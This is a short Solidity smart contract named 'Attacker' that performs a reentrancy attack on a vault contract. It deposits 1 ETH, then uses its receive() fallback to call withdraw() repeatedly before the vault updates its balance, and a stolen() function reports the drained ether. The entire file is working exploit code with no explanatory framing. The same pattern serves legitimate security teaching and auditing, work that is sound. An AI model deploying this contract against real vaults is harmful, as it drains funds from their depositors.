// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IVault {
    function deposit() external payable;
    function withdraw() external;
}

contract Attacker {
    IVault public vault;

    constructor(address vaultAddress) {
        vault = IVault(vaultAddress);
    }

    function attack() external payable {
        require(msg.value >= 1 ether, "Send at least 1 ETH");
        vault.deposit{value: 1 ether}();
        vault.withdraw();
    }

    // Runs automatically when the vault sends ETH to us
    receive() external payable {
        if (address(vault).balance >= 1 ether) {
            vault.withdraw(); // re-enter before our balance is zeroed
        }
    }

    function stolen() external view returns (uint256) {
        return address(this).balance;
    }
}
